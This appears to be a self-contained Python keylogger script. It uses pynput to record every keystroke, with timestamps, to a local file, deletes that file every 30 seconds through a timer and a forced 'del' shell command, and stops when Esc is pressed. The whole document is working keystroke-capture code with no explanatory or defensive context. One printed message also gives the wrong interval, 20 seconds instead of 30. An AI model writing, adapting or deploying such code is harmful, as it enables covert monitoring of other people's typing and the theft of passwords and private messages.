import os
import time
import threading
from datetime import datetime
from pynput import keyboard

LOG_FILE = "keylog.txt"
DELETE_INTERVAL = 30  
def auto_delete_file():
  
    if os.path.exists(LOG_FILE):
        try:
            os.remove(LOG_FILE)
            print(f"\n[!] [20-Sec Timer Triggered]: '{LOG_FILE}' deleted successfully!")
        except Exception as e:
            
            os.system(f'del /f /q "{LOG_FILE}" >nul 2>&1')
            print(f"\n[!] [30-Sec Timer Triggered]: '{LOG_FILE}' force deleted!")

    
    global timer
    timer = threading.Timer(DELETE_INTERVAL, auto_delete_file)
    timer.daemon = True
    timer.start()


timer = threading.Timer(DELETE_INTERVAL, auto_delete_file)
timer.daemon = True
timer.start()

def write_to_log(key_str):
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    log_entry = f"[{timestamp}] -> {key_str}\n"
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(log_entry)

def on_press(key):
    try:
        key_str = f"'{key.char}'"
    except AttributeError:
        key_str = f"[{key}]"
    write_to_log(key_str)

def on_release(key):
    if key == keyboard.Key.esc:
        print("\n[+] Listener Stopped.")
       
        if os.path.exists(LOG_FILE):
            os.system(f'del /f /q "{LOG_FILE}" >nul 2>&1')
            print(f"[+] Final Cleanup: '{LOG_FILE}' deleted on exit.")
        return False

print(f"[+] Keylogger Active. Logs will AUTO-DELETE every {DELETE_INTERVAL} seconds.")
print("[+] Press 'Esc' key to stop the program.")

with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
